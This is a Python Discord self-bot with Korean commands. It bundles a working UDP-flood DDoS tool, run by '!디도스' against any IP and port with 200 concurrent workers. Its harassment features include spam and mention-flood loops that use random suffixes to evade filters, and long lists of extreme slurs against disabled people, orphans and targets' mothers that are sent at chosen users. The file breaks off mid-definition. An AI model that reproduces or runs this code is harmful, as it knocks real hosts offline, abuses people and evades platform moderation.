import os
import asyncio
import time
import json
import datetime
import random
import string
import socket
from threading import Thread

# ──────────────────────────────────────────
# WORKERS 상수 (가동시간 명령어에서 사용)
WORKERS = 200
# ──────────────────────────────────────────

import discord
from discord.ext import commands
from flask import Flask
from googletrans import Translator
import aiohttp
from googleapiclient.discovery import build
from deep_translator import GoogleTranslator

translator = Translator()

# ──────────────────────────────────────────
# vote_config 전역 변수 선언
vote_config = {
    "is_running": False,
    "title": None,
    "options": [],
    "channel": None,
    "interval": 1.0,
    "tasks": []
}
# ──────────────────────────────────────────

app = Flask('')

@app.route('/')
def home():
    return "Bot is alive!"

def run():
    port = int(os.environ.get("PORT", 8080))
    app.run(host='0.0.0.0', port=port)

def keep_alive():
    t = Thread(target=run)
    t.daemon = True
    t.start()

keep_alive()

base_dir = os.path.dirname(os.path.abspath(__file__))
audio_path = os.path.join(base_dir, "audio.mp3")

bot = commands.Bot(command_prefix='!', self_bot=True, help_command=None, reconnect=True)

target_id = None
target_name = ""
gungsung_active = False
gungsung_msg = ""
gungsung_delay = 0.2

spam_active = False
spam_msg = ""
spam_delay = 0.2

spam_channel = None

auto_emoji = False
emoji_type = "🖕"
typing_lock = False
bad_loop = False
zombie_loop = False
god_loop = False
group_loop = False
장애타_루프 = False

mimic_active = False
smart_mimic = False
reaction_active = False
react_emoji = "🖕"
bank_info = "등록된 계좌가 없습니다."

counter_list = [
    "닥쳐 좀 ㅋㅋㅋㅋㅋㅋ",
    "왜 안닥쳐 ㅋㅋㅋㅋ",
    "아니 닥치라니깐?ㅋㅋㅋㅋ",
    "아가리찢어버리기전에닥쳐ㅋㅋㅋ",
    "뭐이리 말이 많아 닥쳐 좀 ㅋㅋ",
    "너 재미없다고 닥치라고 ㅋㅋ"
]

근성_loop = False
근성_seconds = 1.0
근성_text = None
근성_channel = None

도배_loop = False
도배_seconds = 1.0
도배_text = None
도배_channel = None

mention_loop = False
mention_target = None
mention_delay = 1.0
mention_channel = None

typing_loop = False
typing_channel = None

group_seconds = 1.5
group_name_val = None
group_channel = None

jail_speed = 1.0
장애타_channel = None

mention_jail_loop = False
mention_jail_target = None
mention_jail_speed = 1.0
mention_jail_channel = None

rap_loop = False
rap_target = None
rap_speed = 1.0
rap_channel = None

ddos_task = None
ddos_running = False
ddos_duration = 0
ddos_target = None
ddos_start_time = 0.0

BOT_START_TIME = time.time()

packets_sent = 0
bytes_sent = 0

PACKET_SIZE = 1400
CONCURRENCY = 200

VOICE_BACKUP_FILE = "voice_backup.json"

connection_flags = {}

voice_clients = {}
audio_players = {}
AUDIO_FILE_PATH = "audio.mp3"

장애타_리스트 = [
    "개새기야시발새기야고아새기야장애새기야버러지새기야개진다새기야개좆같은새기야개자페아새기야버러지새기야고아새기야호로새기야농아새기야거지새기야미친새기야또라이새기야자폐아새기야장애인새기야버러지새기야고아새기야농아새기야호로새기야거지새기야자폐아새기야거지새기야쓰레기새기야장애인새기야",
    "애미애비창녀새끼야미친새끼야미친척하지마개농아새기야종자새기야개스래기새기야애미애비게보지새기야병신새기야벌레새기야버러지새기야미친새기야또라이새기야거지새기야버러지새기야미친새기야애미장애인새기야",
    "애미애비갖다가패기전에갖다꺼져니애미애비강형욱블로킹조지니깐낑낑대면서달아나는새끼야거지새기야버러지새기야자폐아새기야호로새기야거지새기야병신새기야쓰레기새기야장애인호로거지자폐아새기야",
    "애미갖다가먹어버리기전에닥쳐시발새기야개새기야상그지새기야개드러븐새기야개같은새기야애미개죽음당한새기야거지새기야버러지새기야장애인새기야자폐아새기야호로새기야거지새기야",
    "애미애비벌레새기야하등한새기야자페아새기야개벌레새기야개미친새기야어멍다리뒤진새기야애미장애인자폐아새기야이버러지련아씹새끼야밑바닥찌끄레기만도못하는쓰레기자식아농아새끼야",
    "애미디진새기야시발새기야샹고아새기야미친새기야개벌레새기야샹그지새기야미친새기야애미애비디져버린새끼야미친새끼야종자새끼야개거러거지새끼야버러지병신련아",
    "개벌레새기야샹고아새기야시발새기야개미친새기야샹그지새기야개고아새기야개벌레새기야애미애비디져버린새끼야미친새끼야종자새끼야개거러거지새끼야버러지병신련아",
    "애미줘터진새기야진다새기야개벌레새기야샹그지새기야개고아새기야개그지새기야개어망구뒤진새기야이씨발놈아그니까너약하다니까병신새끼야장애인새끼야기초생활수급자집안이쓰레기자식아병신새끼야애미애비쓰레기새끼야미친새끼야거지새끼야버러지야시발새끼야장애인련아벌레새끼야거러지새끼야거지새기야버러지새기야장애인새기야",
    "개미친새기야시발새기야샹그지새기야개벌레새기야농아새기야미친새기야농아새기야종자새기야이버러지련아씹새끼야밑바닥찌끄레기만도못하는쓰레기자식아농아새끼야",
    "야라이시발새기야대가리아둔한새기야개멍청한진다새기야개벌레새기야애미애비창녀촌에서일하는새기야이버러지련아씹새끼야밑바닥찌끄레기만도못하는쓰레기자식아농아새끼야",
    "미친새기야시발새기야샹그지새기야좆같은새기야멍청한새기야애미애비개창녀새기야개진다새기야쥐좆만도못한쓰레기새끼야거지새끼야시발새끼야장애인새끼야거지새끼야시발새끼야버러지련아",
    "개좆같은농아새기야기형아새기야개벌레새기야좆같은장애인새기야미친새기야시발새기야샹고아새기야", 
    "미친년아시발새기야개장애인새기야고아새기야개벌레새기야개장애인새기야시발새기야미친새기야시발새기야개고아새기야",
    "개좆같은장애인새기야시발새기야개벌레새기야샹고아새기야시발새기야개벌레새기야말뒤지게못하는새기야애미애비창놈새끼야병신새끼야장애인새끼야버러지새끼야애미육변기새끼야애미애비개죽음당한새끼야병신아",
    "느금마보지개보지말봉지십봉지개보지물봉지시발새기야미친새기야느금마보지좆같이딱딱한새기야시발새기야애미보지에창꼽혀장기빼버릴라시발새끼야병신새끼야장애인새끼야애미지역대표걸레련아애미애비죽어버린병신새끼야애비술먹고집나간쓰레기자식아병신련아",
    "시발새기야미친새기야개장애인새기야샹그지새기야시발새기야개벌레새기야개하등한새기야개자페아새기야거렁뱅이새기야",
    "샹그지새기야시발좆같은년아개같은새기야대가리갖다가찍어버리기전에꺼져",
    "벌레새기야시발새기야개장애인새기야개병신새기야개비응신새기야거러지새기야",
    "미친년아시발새기야개장애인새기야개거렁뱅이새기야버러지새기야농아새기야애미애비죽은씨발놈아개새끼야시발새끼야미친새끼야거지련아버러지련아씹놈아개새끼야약한좆밥새끼야",
    "좆같은벌레새기야꿈틀거리지마벌레새기야생각도못하는장애새기야고아새기야애미애비디진새끼야병신새끼야장애인새끼야거지새끼야버러지새끼야애미매춘하다걸린새끼야",
    "시발새기야미친새기야샹고아새기야상그지새기야개드러븐새기야개스래기새기야",
    "애미창녀새기야디진새기야시발새기야애미애비개창녀새기야개상그지새기야버러지새기야",
    "좆같은새기야씨발년아개장애인새기야애미애비갖다가패기전에꺼져개진다새기야농아새기야",
    "멍청한새기야개벌레새기야타속좆같이느린새기야거러지새기야손가락존나뚱뚱한새기야",
    "애미줘터진새기야진다새기야개벌레새기야개농아새기야개종자새기야개창녀새기야개보지새기야",
    "니뭐해벌레새기야시발새기야아둔한새기야개벌레새기야개거렁뱅이새기야말도못하는개장애새기야",
    "좆같은새기야시발새기야개벌레새기야개스래기새기야개미친새기야스래기새기야드러븐새기야",
    "씨발새기야미친새기야개장애인새기야샹고아새기야패기전에갖다꺼져진다새기야종자새기야",
    "좆장애인새기야벌레새기야시발새기야미친새기야그지새기야버러지거러지새기야",
    "애미디진장애인새기야샹고아새기야애미애비와사바리털어버릴라시발새기야개새기야",
    "벌레새기야시발새기야개장애인년아시발새기야애미창녀새기야애미갖다가먹어버리기전에닥쳐",
    "미친년아장애인새기야시발새기야개장애인새기야샹그지새기야개벌레새기야샹고아새기야미친년아시발새기야개벌레새기야개장애인년아",
    "시발년아장애인새기야대가리아둔한새기야미친새기야스래기새기야드러븐새기야",
    "벌레년아시발새기야개장애인새기야좆같은새기야개진다새기야개기형아새기야",
    "시발새기야미친새기야타속좆같이느린애미줘터진진다새기야시발새기야",
    "애미디진스레기새기야시발새기야개자페아새기야애미개보지새기야개진다새기야",
    "샹그지새기야개벌레새기야샹고아새기야애미애비개씨발새끼야병신새기야",
    "에미디진장애인새기야샹고아새기야말상좆같이못하는새기야개고아새기야",
    "야라이시발새기야개미친새기야농아새기야스레기새기야시발새기야미친새기야애미애비죽은좆시발놈아병신새끼야중국인련아가족무비자입국하는병신버러지인간말종새끼야",
    "애미창녀새기야진다새기야개벌레새기야개고아새기야거지새기야상그지좆같은새기야",
    "샹고아새기야미친새기야시발새기야미친새기야개장애인새기야샹고아새기야버러지새기야고아새기야호로새기야농아새기야거지새기야",
    "씨발새기야미친새기야샹그지새기야시발미친새기야개농아새기야외소형새기야장애새기야",
    "미친년아장애인농아버러지새기야개좆븅신새기야개좆만한새기야개거지새기야장애인새기야애미터진새기야거지새기야미친년아",
    "개씹좆같은장애인애미기형아새기야개벌레새기야존나만만한새기야말도못하는장애새기야",
    "좆같은자폐아새기야미친새기야샹그지새기야대가리아둔한새기야상그지새기야애미개버러지고아농아호로새기야장애인새기야자폐아새기야능종자새기야",
    "미친새기야개벌레새기야샹그지새기야미친새기야개자페아새기야거지새기야애미애비디진새끼야병신새끼야장애인새끼야거지새끼야버러지새끼야애미매춘하다걸린새끼야",
]

rap_list = [
    "느금마 김치찌개 장인",
    "느금마 된장찌개 장인",
    "니엄마 순두부찌개 장인",
    "니엄마 제육볶음 장인",
    "느금마 김치찌개 장인",
    "느금마 된장찌개 장인",
    "니엄마 순두부찌개 장인",
    "니엄마 제육볶음 장인",
    "느금마 요리잘해서 요리조리 팔려나가",
    "동네에다가 소문나 이리저리 팔려나가",
    "아파트 주민들 사이에서 핵인싸",
    "모르는 주민들도 너네부모에게 인사",
    "너네엄마 인플로 언서",
    "50먹고 제로투 릴스찍는다",
    "나는인마 너네엄마가 몸을판다",
    "하지만 가정파탄날까봐 참아",
    "너네집에서 밥얻어먹을때",
    "안방에서 몰래 수근수근 마치 이수근",
    "누나라고하니 바로 고기반찬 올린다",
    "다먹고 나니 윗도리 동시에 바로 그냥 올린다",
    "천박보이즈는 항상 서로를 의심해",
    "서로에게 부모님 소개를 안하지",
    "왜냐면 40대 50대 전부다 안가리지",
    "하지만 걱정마라 몰래만나니까 안심해",
    "업소녀처럼 겁이업소",
    "느금마 당돌한 모습이 매력적",
    "판도라 티비에서 본듯해",
    "판다같은 아줌마들과 다른눈",
    "느금마 김치찌개 장인",
    "느금마 된장찌개 장인",
    "니엄마 순두부찌개 장인",
    "니엄마 제육볶음 장인",
    "느금마 김치찌개 장인",
    "느금마 된장찌개 장인",
    "니엄마 순두부찌개 장인",
    "니엄마 제육볶음 장인",
    "니엄마 니아빠 니엄빠",
    "존나게 천재인데 둘이 섹스하다가 나은건 넌데",
    "시발 넌 걸레 마냥 빨아도 걸레",
    "너네 부모님 집은 동탄시티",
    "너는 시발 부르는건 응디시티",
    "30살 넘어도 하는건 집이나 지킴",
    "너네집에 주차된건 벤츠 E클",
    "너네 엄마 젊을때 얼굴이 베이글 상이지",
    "존나게 맛있는건 느금마 아침 밥상이지",
    "느금마 맛도 짱이지 너네 할머니 맛은 존나게 넓지",
    "팔아도 아빠도 할아버지도 존나게 벌지",
    "너네부모님은 존나게 땅부자지",
    "니엄마 애아빠 덕에 무료로 홍콩갔지",
    "옷장에 명품이 많아",
    "그거다 니엄마꺼",
    "니아빠 삼성전자 다녀",
    "그래서 명품을 사자",
    "엄마 엄마이갓 집술건도 공동묘지다",
    "느금마 김치찌개 장인",
    "느금마 된장찌개 장인",
    "니엄마 순두부찌개 장인",
    "니엄마 제육볶음 장인",
    "느금마 김치찌개 장인",
    "느금마 된장찌개 장인",
    "니엄마 순두부찌개 장인",
    "니엄마 제육볶음 장인",
    "느금마 밀양 박씨",
    "간장게장 담그기 장인",
    "누구나 쉽게 볼 수 없지",
    "나의 손버릇 마치 사기",
    "니 아빠 없을 때마다",
    "나에게 말해 빨리와 자기",
    "아 맞다 이거 이런 곡 아니지",
    "순간 까먹었어 잠시",
    "평소에는 착한 아들놈",
    "근데 불이붙음 못막아 씨발 아무도",
    "천박보이즈 새끼들은 답이없고",
    "난 얘네 엄마 본적없어 단 한명도",
    "놀 땐 걍 놀아 화끈하게",
    "침을 먼저 흘려대지 파블로프의 개",
    "푸씨년 왜그리 발악을 해",
    "뭘 바라는데",
    "존나 발작을 해",
    "뭔 사랑을 해",
    "꺼져 씨발년아 개쳐맞기전에",
    "사랑한단 말은 집안일 하는",
    "니엄마한테나 가서전해",
    "이럼 또 니년은 슬퍼",
    "하는 척 울걸",
    "그럼 난 슬쩍",
    "지갑을 훔쳐",
    "조던을 신고",
    "날아가 불꽃",
    "슛으로 부셔",
    "너네 가정을 느금마",
]

async def flood_worker(target_ip, target_port, stop_event):
    """UDP 패킷을 계속 쏘는 워커 1개"""
    global packets_sent, bytes_sent

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setblocking(False)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    payload = b"X" * PACKET_SIZE

    try:
        while not stop_event.is_set():
            try:
                sock.sendto(payload, (target_ip, target_port))
                packets_sent += 1
                bytes_sent += PACKET_SIZE
            except BlockingIOError:
                pass
            except OSError:
                pass
            await asyncio.sleep(0)
    finally:
        sock.close()


async def ddos_runner(target_ip, target_port, duration):
    global ddos_running, ddos_start_time
    stop_event = asyncio.Event()
    ddos_start_time = time.time()

    tasks = [
        asyncio.create_task(flood_worker(target_ip, target_port, stop_event))
        for _ in range(CONCURRENCY)
    ]

    try:
        if duration > 0:
            await asyncio.sleep(duration)
            stop_event.set()
        else:
            await stop_event.wait()
    finally:
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        ddos_running = False

async def play_again(ctx, vc, guild_id):
    if guild_id in audio_players and not vc.is_playing():
        try:
            audio_source = discord.FFmpegPCMAudio(AUDIO_FILE_PATH, options="-filter:a 'volume=50.0'")
            transformed_source = discord.PCMVolumeTransformer(audio_source, volume=50.0)
            audio_players[guild_id] = transformed_source
            vc.play(transformed_source, after=lambda e: ctx.bot.loop.create_task(play_again(ctx, vc, guild_id)))
        except Exception as e:
            print(f"반복 재생 오류: {e}")

def generate_random_string():
    lower = string.ascii_lowercase
    upper = string.ascii_uppercase
    digits = string.digits
    symbols = "!@#$%^&*"
    
    return (
        random.choice(lower) + 
        ''.join(random.choices(digits, k=4)) + 
        random.choice(upper) + 
        ''.join(random.choices(lower, k=2)) + 
        random.choice(symbols)
    )

async def background_vote_task():
    while True:
        try:
            if vote_config["is_running"] and vote_config["title"] and vote_config["options"] and vote_config["channel"]:
                rand_str = generate_random_string()
                poll_title = f"{vote_config['title']} {rand_str}"

                poll = discord.Poll(question=poll_title, duration=datetime.timedelta(hours=24))
                
                for opt in vote_config["options"]:
                    poll.add_answer(text=opt)

                await vote_config["channel"].send(poll=poll)
                await asyncio.sleep(vote_config["interval"])
            else:
                await asyncio.sleep(0.1)
        except discord.HTTPException:
            await asyncio.sleep(2)
        except Exception:
            await asyncio.sleep(1)

async def background_근성_task():
    global 근성_loop, 근성_seconds, 근성_text, 근성_channel
    while True:
        try:
            if 근성_loop and 근성_text and 근성_channel:
                rand_str = generate_random_string()
                msg = f"{근성_text} {rand_str}"
                await 근성_channel.send(msg)
                await asyncio.sleep(근성_seconds)
            else:
                await asyncio.sleep(0.1)
        except discord.HTTPException:
            await asyncio.sleep(2)
        except Exception:
            await asyncio.sleep(1)

async def background_도배_task():
    global 도배_loop, 도배_seconds, 도배_text, 도배_channel
    while True:
        try:
            if 도배_loop and 도배_text and 도배_channel:
                rand_str = generate_random_string()
                msg = f"{도배_text} {rand_str}"
                await 도배_channel.send(msg)
                await asyncio.sleep(도배_seconds)
            else:
                await asyncio.sleep(0.1)
        except discord.HTTPException:
            await asyncio.sleep(2)
        except Exception:
            await asyncio.sleep(1)

async def background_멘션_task():
    global mention_loop, mention_target, mention_delay, mention_channel
    while True:
        try:
            if mention_loop and mention_target and mention_channel:
                rand_str = generate_random_string()
                msg = f"{mention_target.mention} {rand_str}"
                await mention_channel.send(msg)
                await asyncio.sleep(mention_delay)
            else:
                await asyncio.sleep(0.1)
        except discord.HTTPException:
            await asyncio.sleep(2)
        except Exception:
            await asyncio.sleep(1)

async def background_그룹_task():
    global group_loop, group_seconds, group_name_val, group_channel
    while True:
        try:
            if group_loop and group_name_val and group_channel:
                rand_str = generate_random_string()
                random_spaces = " " * random.randint(1, 5)
                new_title = f"{group_name_val} {rand_str}{random_spaces}"
                await group_channel.edit(name=new_title)
                await asyncio.sleep(group_seconds)
            else:
                await asyncio.sleep(0.1)
        except discord.HTTPException:
            await asyncio.sleep(2)
        except Exception:
            await asyncio.sleep(1)


async def background_입력_task():
    global typing_loop, typing_channel
    while True:
        try:
            if typing_loop and typing_channel:
                async with typing_channel.typing():
                    await asyncio.sleep(9.0)
            else:
                await asyncio.sleep(0.1)
        except Exception:
            await asyncio.sleep(1)

async def background_장애타_task():
    global 장애타_루프, 장애타_리스트, jail_speed, 장애타_channel
    while True:
        try:
            if 장애타_루프 and 장애타_리스트 and 장애타_channel:
                for 문장 in 장애타_리스트:
                    if not 장애타_루프:
                        break
                    await 장애타_channel.send(문장)
                    await asyncio.sleep(jail_speed)
            else:
                await asyncio.sleep(0.1)
        except discord.HTTPException:
            await asyncio.sleep(2)
        except Exception:
            await asyncio.sleep(1)

async def background_멘션타_task():
    global mention_jail_loop, mention_jail_target, mention_jail_speed, mention_jail_channel
    while True:
        try:
            if mention_jail_loop and mention_jail_target and mention_jail_channel and 장애타_리스트:
                for 문장 in 장애타_리스트:
                    if not mention_jail_loop:
                        break
                    msg = f"<@{mention_jail_target}> {문장}"
                    await mention_jail_channel.send(msg)
                    await asyncio.sleep(mention_jail_speed)
            else:
                await asyncio.sleep(0.1)
        except discord.HTTPException:
            await asyncio.sleep(2)
        except Exception:
            await asyncio.sleep(1)

async def background_rap_task():
    global rap_loop, rap_target, rap_speed, rap_channel
    while True:
        try:
            if rap_loop and rap_target and rap_channel and rap_list:
                for 문장 in rap_list:
                    if not rap_loop:
                        break
                    msg = f"<@{rap_target}> {문장}"
                    await rap_channel.send(msg)
                    await asyncio.sleep(rap_speed)
            else:
                await asyncio.sleep(0.1)
        except discord.HTTPException:
            await asyncio.sleep(2)
        except Exception:
            await asyncio.sleep(1)

def save_voice_backup(guild_id, channel_id):
    data = {}
    if os.path.exists(VOICE_BACKUP_FILE):
        try:
            with open(VOICE_BACKUP_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
        except:
            pass
    data[str(guild_id)] = channel_id
    with open(VOICE_BACKUP_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=4)

def load_voice_backup(guild_id):
    if os.path.exists(VOICE_BACKUP_FILE):
        try:
            with open(VOICE_BACKUP_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                return data.get(str(guild_id))
        except:
            pass
    return None

def remove_voice_backup(guild_id):
    if os.path.exists(VOICE_BACKUP_FILE):
        try:
            with open(VOICE_BACKUP_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            if str(guild_id) in data:
                del data[str(guild_id)]
                with open(VOICE_BACKUP_FILE, "w", encoding="utf-8") as f:
                    json.dump(data, f, ensure_ascii=False, indent=4)
        except:
            pass

def save_global_backup(guild_id, data):
    with open(f"backup_{guild_id}.json", "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=4)

def load_global_backup(guild_id):
    try:
        with open(f"backup_{guild_id}.json", "r", encoding="utf-8") as f:
            return json.load(f)
    except FileNotFoundError:
        return None

@bot.event
async def setup_hook():
    bot.loop.create_task(background_vote_task())
    bot.loop.create_task(background_근성_task())
    bot.loop.create_task(background_도배_task())
    bot.loop.create_task(background_멘션_task())
    bot.loop.create_task(background_입력_task())
    bot.loop.create_task(background_그룹_task())
    bot.loop.create_task(background_장애타_task())
    bot.loop.create_task(background_멘션타_task())
    bot.loop.create_task(background_rap_task())

@bot.command(name="서버복사")
async def 서버복사(ctx):
    if not ctx.guild:
        await ctx.send("서버 내에서만 사용할 수 있는 명령어입니다.")
        return
    
    guild = ctx.guild
    
    backup_data = {
        "roles": [],
        "categories": [],
        "channels": []
    }
    
    roles = sorted([r for r in guild.roles if not r.managed and r != guild.default_role], key=lambda r: r.position, reverse=True)
    for role in roles:
        backup_data["roles"].append({
            "name": role.name,
            "permissions": role.permissions.value,
            "color": role.color.value,
            "hoist": role.hoist,
            "mentionable": role.mentionable
        })
        
    def get_channel_overwrites(channel):
        overwrites_data = {}
        for target, overwrite in channel.overwrites.items():
            if isinstance(target, discord.Role):
                target_key = f"role_{target.name}"
            elif isinstance(target, discord.Member):
                continue
            else:
                continue
            
            allow, deny = overwrite.pair()
            overwrites_data[target_key] = {
                "allow": allow.value,
                "deny": deny.value
            }
        return overwrites_data

    for category in guild.categories:
        cat_data = {
            "name": category.name,
            "overwrites": get_channel_overwrites(category),
            "channels": []
        }
        
        for channel in category.channels:
            if isinstance(channel, discord.TextChannel):
                cat_data["channels"].append({
                    "type": "text",
                    "name": channel.name,
                    "topic": channel.topic,
                    "slowmode": channel.slowmode_delay,
                    "overwrites": get_channel_overwrites(channel)
                })
            elif isinstance(channel, discord.VoiceChannel):
                cat_data["channels"].append({
                    "type": "voice",
                    "name": channel.name,
                    "bitrate": channel.bitrate,
                    "user_limit": channel.user_limit,
                    "overwrites": get_channel_overwrites(channel)
                })
        backup_data["categories"].append(cat_data)
        
    for channel in guild.text_channels:
        if channel.category is None:
            backup_data["channels"].append({
                "type": "text",
                "name": channel.name,
                "topic": channel.topic,
                "slowmode": channel.slowmode_delay,
                "overwrites": get_channel_overwrites(channel)
            })
            
    for channel in guild.voice_channels:
        if channel.category is None:
            backup_data["channels"].append({
                "type": "voice",
                "name": channel.name,
                "bitrate": channel.bitrate,
                "user_limit": channel.user_limit,
                "overwrites": get_channel_overwrites(channel)
            })
            
    save_global_backup(guild.id, backup_data)
    await ctx.send("``` ♱ 역할 및 채널 권한을 포함하여 서버를 똑같이 복사했습니다. ♱ ```")

@bot.command(name="서버복구")
async def 서버복구(ctx, source_guild_id: int = None):
    if not ctx.guild:
        await ctx.send("서버 내에서만 사용할 수 있는 명령어입니다.")
        return
    
    guild = ctx.guild
    target_id = source_guild_id if source_guild_id else guild.id
    
    data = load_global_backup(target_id)
    if not data:
        await ctx.send("``` ♱ 저장된 서버 복사본이 없습니다. 먼저 !서버복사 를 진행해주세요. ♱ ```")
        return
    
    try:
        created_roles = {}
        created_roles["role_@everyone"] = guild.default_role

        for r_info in data["roles"]:
            try:
                perm = discord.Permissions(r_info["permissions"])
                col = discord.Color(r_info["color"])
                new_role = await guild.create_role(
                    name=r_info["name"],
                    permissions=perm,
                    color=col,
                    hoist=r_info["hoist"],
                    mentionable=r_info["mentionable"]
                )
                created_roles[f"role_{r_info['name']}"] = new_role
                await asyncio.sleep(0.3)
            except Exception as e:
                print(f"역할 생성 실패 ({r_info['name']}): {e}")
                
        def build_overwrites(ov_data):
            overwrites = {}
            for target_key, p_values in ov_data.items():
                if target_key in created_roles:
                    role_obj = created_roles[target_key]
                    allow = discord.Permissions(p_values["allow"])
                    deny = discord.Permissions(p_values["deny"])
                    overwrites[role_obj] = discord.PermissionOverwrite.from_pair(allow, deny)
            return overwrites

        for cat_info in data["categories"]:
            try:
                cat_overwrites = build_overwrites(cat_info.get("overwrites", {}))
                new_cat = await guild.create_category(
                    name=cat_info["name"],
                    overwrites=cat_overwrites
                )
                await asyncio.sleep(0.3)
                
                for ch_info in cat_info["channels"]:
                    ch_overwrites = build_overwrites(ch_info.get("overwrites", {}))
                    if ch_info["type"] == "text":
                        await guild.create_text_channel(
                            name=ch_info["name"],
                            category=new_cat,
                            topic=ch_info["topic"],
                            slowmode_delay=ch_info["slowmode"],
                            overwrites=ch_overwrites
                        )
                    elif ch_info["type"] == "voice":
                        await guild.create_voice_channel(
                            name=ch_info["name"],
                            category=new_cat,
                            bitrate=ch_info["bitrate"],
                            user_limit=ch_info["user_limit"],
                            overwrites=ch_overwrites
                        )
                    await asyncio.sleep(0.3)
            except Exception as e:
                print(f"카테고리 생성 실패 ({cat_info['name']}): {e}")
                
        for ch_info in data["channels"]:
            try:
                ch_overwrites = build_overwrites(ch_info.get("overwrites", {}))
                if ch_info["type"] == "text":
                    await guild.create_text_channel(
                        name=ch_info["name"],
                        topic=ch_info["topic"],
                        slowmode_delay=ch_info["slowmode"],
                        overwrites=ch_overwrites
                    )
                elif ch_info["type"] == "voice":
                    await guild.create_voice_channel(
                        name=ch_info["name"],
                        bitrate=ch_info["bitrate"],
                        user_limit=ch_info["user_limit"],
                        overwrites=ch_overwrites
                    )
                await asyncio.sleep(0.3)
            except Exception as e:
                print(f"채널별 채널 생성 실패 ({ch_info['name']}): {e}")
                
        try:
            os.remove(f"backup_{target_id}.json")
        except:
            pass
            
        await ctx.send("``` ♱ 역할 및 권한을 포함하여 정상적으로 서버를 복구(복제) 하였습니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 서버 복구 중 오류 발생: {e} ♱ ```")

deleted_cache = {}
edited_cache = {}

def make_message(msg_text):
    lower1 = random.choice(string.ascii_lowercase)
    numbers = ''.join(random.choice(string.digits) for _ in range(4))
    upper = random.choice(string.ascii_uppercase)
    lower2 = ''.join(random.choice(string.ascii_lowercase) for _ in range(2))
    symbol = random.choice("!@#$%^&*")
    suffix = f"{lower1}{numbers}{upper}{lower2}{symbol}"
    return f"{msg_text} {suffix}"


def 우회_난수_부호():
    lower1 = random.choice(string.ascii_lowercase)
    numbers = ''.join(random.choice(string.digits) for _ in range(4))
    upper = random.choice(string.ascii_uppercase)
    lower2 = ''.join(random.choice(string.ascii_lowercase) for _ in range(2))
    symbol = random.choice("!@#$%^&*")
    return f" {lower1}{numbers}{upper}{lower2}{symbol}"


def fix_count(count):
    if count < 1:
        return 1
    if count > 5:
        return 5
    return count

@bot.event
async def on_ready():
    print(f'-> ONLINE: {bot.user.name} Credit: demian2880')
    
    for guild in bot.guilds:
        saved_channel_id = load_voice_backup(guild.id)
        if saved_channel_id:
            channel = guild.get_channel(saved_channel_id)
            if channel and isinstance(channel, discord.VoiceChannel):
                try:
                    await guild.change_voice_state(channel=channel, self_mute=True, self_deaf=True)
                    print(f"[{guild.name}] 백업 복구: {channel.name} 채널에 자동 재입장했습니다.")
                except Exception as e:
                    print(f"[{guild.name}] 자동 재입장 실패: {e}")
    
@bot.command(name="가동시간")
async def uptime(ctx):
    now = time.time()
    elapsed = now - BOT_START_TIME

    days, rem = divmod(int(elapsed), 86400)
    hours, rem = divmod(rem, 3600)
    minutes, seconds = divmod(rem, 60)

    start_str = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(BOT_START_TIME))
    now_str = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(now))

    if ddos_running:
        flood = f"🔥 **작동 중** → `{ddos_target[0]}:{ddos_target[1]}`"
    else:
        flood = "💤 대기 중"

    msg = (
        "```ansi\n"
        "\u001b[1;36m╔══════════════════════════════════════╗\u001b[0m\n"
        "\u001b[1;36m║\u001b[0m  \u001b[1;33m⚡ SEOWOL SELFBOT UPTIME ⚡\u001b[0m          \u001b[1;36m║\u001b[0m\n"
        "\u001b[1;36m╚══════════════════════════════════════╝\u001b[0m\n"
        "```"
        f"**가동 시간** — `{days}일 {hours}시간 {minutes}분 {seconds}초`\n"
        f"**시작 시각** — `{start_str} UTC`\n"
        f"**현재 시각** — `{now_str} UTC`\n"
        f"**워커** — `{WORKERS}개` | **vCPU** — `{os.cpu_count()}`\n"
        f"**DDoS** — {flood}"
    )
    await ctx.send(msg)

@bot.command(name="디도스")
async def ddos(ctx, ip: str, port: int = 80):
    global ddos_task, ddos_running, ddos_target, packets_sent, bytes_sent

    if ddos_running:
        await ctx.send("이미 디도스 진행 중입니다. `!디도스중지` 먼저 하세요.")
        return

    ddos_target = (ip, port)
    ddos_running = True
    packets_sent = 0
    bytes_sent = 0

    ddos_task = asyncio.create_task(ddos_runner(ip, port, ddos_duration))
    await ctx.send(
        f"디도스 시작: `{ip}:{port}` "
        f"(기간: {'무한' if ddos_duration == 0 else f'{ddos_duration}초'})"
    )


@bot.command(name="디도스설정")
async def ddos_set(ctx, seconds: int):
    global ddos_duration
    ddos_duration = seconds
    await ctx.send(
        f"디도스 지속 시간 설정: `{seconds}초` "
        f"({'무한' if seconds == 0 else ''})"
    )


@bot.command(name="디도스중지")
async def ddos_stop(ctx):
    global ddos_running
    if not ddos_running or ddos_task is None:
        await ctx.send("진행 중인 디도스가 없습니다.")
        return
    ddos_task.cancel()
    ddos_running = False
    await ctx.send("디도스 중지됨.")


@bot.command(name="디도스상태")
async def ddos_status(ctx):
    if not ddos_running:
        await ctx.send("대기 중.")
        return
    elapsed = time.time() - ddos_start_time
    mb = bytes_sent / (1024 * 1024)
    await ctx.send(
        f"실행 중: `{ddos_target[0]}:{ddos_target[1]}`\n"
        f"경과: {elapsed:.1f}초\n"
        f"패킷: {packets_sent:,}\n"
        f"전송량: {mb:.1f} MB"
    )

@bot.command()
async def 근성설정(ctx, seconds: float = None):
    global 근성_seconds
    if seconds is None:
        await ctx.send("``` ♱ 사용법: !근성설정 <초> ♱ ```")
        return
    근성_seconds = seconds
    await ctx.send(f"``` ♱ 근성 속도를 {seconds}초(으)로 설정완료 ♱ ```")

@bot.command()
async def 근성시작(ctx, *, text: str = None):
    global 근성_loop, 근성_text, 근성_channel
    if text is None:
        await ctx.send("``` ♱ 사용법: !근성시작 <문구> ♱ ```")
        return
    근성_channel = ctx.channel
    근성_text = text
    근성_loop = True
    await ctx.send(f"``` ♱ 근성 스패밍 시작. (간격: {근성_seconds}초) ♱ ```")

@bot.command()
